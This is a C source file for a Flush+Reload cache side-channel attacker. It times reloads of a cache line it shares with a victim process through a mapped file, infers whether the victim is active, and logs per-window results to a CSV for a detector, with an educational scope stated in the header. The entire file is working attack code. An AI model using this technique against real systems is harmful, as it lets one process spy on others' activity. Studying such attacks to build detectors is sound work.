/*
 * attacker_shared.c - Flush+Reload attacker that spies on a SEPARATE victim
 * process through a shared file.
 *
 * Pairs with the victim program that maps "victim/shared_target.bin" with
 * MAP_SHARED and, in "active" mode, reads one byte (target[0]) over and over.
 * Because both processes map the SAME file, they share the same physical
 * cache line. This attacker flushes that line, lets the victim (maybe) run,
 * then times a reload. A fast reload = the victim just touched the line.
 *
 * Counting hits per time window lets us tell VICTIM ACTIVE from VICTIM IDLE,
 * and it writes the per-window data to a CSV for the detector.
 *
 * SCOPE: educational/defensive. Attacker, victim and target file are all
 * yours, on a machine you own. Cross-process cache sharing needs real
 * hardware (or a VM with the CPU passed through) -- it will read near-zero in
 * a restricted container.
 *
 * BUILD:  gcc -O2 -o attacker_shared attacker_shared.c
 * RUN:    ./attacker_shared --seconds 8 --out activity.csv
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <getopt.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/stat.h>

static inline void cache_flush(const volatile void *p)
{ __asm__ volatile("clflush (%0)" :: "r"(p) : "memory"); }
static inline void mfence(void) { __asm__ volatile("mfence" ::: "memory"); }
static inline uint64_t rdtsc_serial(void)
{ uint32_t lo,hi; __asm__ volatile("lfence\n\trdtsc\n\tlfence":"=a"(lo),"=d"(hi)::"memory");
  return ((uint64_t)hi<<32)|lo; }
static inline uint64_t timed_load(const volatile void *p)
{ uint64_t t0=rdtsc_serial(); __asm__ volatile("movb (%0),%%al"::"r"(p):"al","memory"); return rdtsc_serial()-t0; }
static inline void mem_access(const volatile void *p)
{ __asm__ volatile("movb (%0),%%al"::"r"(p):"al","memory"); }

static double now_ms(void){ struct timespec t; clock_gettime(CLOCK_MONOTONIC,&t); return t.tv_sec*1000.0+t.tv_nsec/1e6; }
static volatile sig_atomic_t stop=0; static void on_sig(int s){(void)s; stop=1;}

/* Calibrate a hit/miss threshold on the target line itself. */
static uint64_t calibrate(const volatile void *l, uint64_t *oh, uint64_t *om)
{
    uint64_t hs=0, ms=0; const int N=100000;
    for(int i=0;i<N;i++){ cache_flush(l); mfence(); ms+=timed_load(l); mem_access(l); hs+=timed_load(l); }
    uint64_t hit=hs/N, miss=ms/N;
    if(oh) *oh=hit;
    if(om) *om=miss;
    if(miss<=hit+20) return hit+80;
    return hit + (miss-hit)*2/5;
}

int main(int argc, char **argv)
{
    const char *path = "victim/shared_target.bin";
    const char *out  = "activity.csv";
    long offset = 0;              /* byte the victim touches (target[0]) */
    double seconds = 8.0;
    double window_ms = 100.0;
    long active_hits = 3;        /* hits/window above which we call it ACTIVE */

    static struct option o[] = {
        {"target",    required_argument, 0, 't'},
        {"offset",    required_argument, 0, 'f'},
        {"seconds",   required_argument, 0, 's'},
        {"window-ms", required_argument, 0, 'w'},
        {"threshold", required_argument, 0, 'T'},
        {"out",       required_argument, 0, 'o'},
        {"help",      no_argument,       0, 'h'},
        {0,0,0,0}
    };
    int c;
    while((c=getopt_long(argc,argv,"t:f:s:w:T:o:h",o,NULL))!=-1){
        switch(c){
        case 't': path=optarg; break;
        case 'f': offset=atol(optarg); break;
        case 's': seconds=atof(optarg); break;
        case 'w': window_ms=atof(optarg); break;
        case 'T': active_hits=atol(optarg); break;
        case 'o': out=optarg; break;
        default:
            printf("usage: %s [--target FILE] [--offset N] [--seconds S] "
                   "[--window-ms W] [--threshold H] [--out CSV]\n", argv[0]);
            return (c=='h')?0:1;
        }
    }

    int fd = open(path, O_RDONLY);
    if(fd==-1){ perror("open target (run the victim's setup first?)"); return 1; }
    struct stat st; fstat(fd, &st);
    size_t map_len = (st.st_size < 4096) ? 4096 : (size_t)st.st_size;
    void *map = mmap(NULL, map_len, PROT_READ, MAP_SHARED, fd, 0);
    close(fd);
    if(map==MAP_FAILED){ perror("mmap"); return 1; }

    volatile uint8_t *target = (volatile uint8_t*)map + offset;

    uint64_t hit=0, miss=0, thr = calibrate(target, &hit, &miss);
    fprintf(stderr,"[attacker_shared] target=%s offset=%ld hit~%llu miss~%llu thr=%llu\n",
            path, offset, (unsigned long long)hit,(unsigned long long)miss,(unsigned long long)thr);

    FILE *csv=fopen(out,"w");
    if(csv) fprintf(csv,"window,probes,hits,hit_rate,state\n");

    signal(SIGINT,on_sig); signal(SIGTERM,on_sig);
    fprintf(stderr,"[attacker_shared] watching the shared line (Ctrl-C to stop)...\n");

    int window=0, active_windows=0;
    double t_end = now_ms()+seconds*1000.0;
    while(!stop && now_ms()<t_end){
        double w_end = now_ms()+window_ms;
        uint64_t probes=0, hits=0;
        while(now_ms()<w_end){
            cache_flush(target); mfence();
            for(volatile int s=0;s<80;s++);         /* give the victim a chance */
            if(timed_load(target) < thr) hits++;
            probes++;
        }
        window++;
        double rate = probes ? (double)hits/probes : 0;
        int is_active = (hits >= (uint64_t)active_hits);
        if(is_active) active_windows++;
        fprintf(stderr,"\r[window %3d] hits=%-5llu probes=%-7llu -> %-6s",
                window,(unsigned long long)hits,(unsigned long long)probes,
                is_active?"ACTIVE":"idle");
        if(csv) fprintf(csv,"%d,%llu,%llu,%.4f,%s\n",window,
                        (unsigned long long)probes,(unsigned long long)hits,rate,
                        is_active?"ACTIVE":"IDLE");
    }
    fprintf(stderr,"\n[attacker_shared] %d windows, %d looked ACTIVE. data -> %s\n",
            window, active_windows, out);
    if(csv) fclose(csv);
    munmap(map, map_len);
    return 0;
}
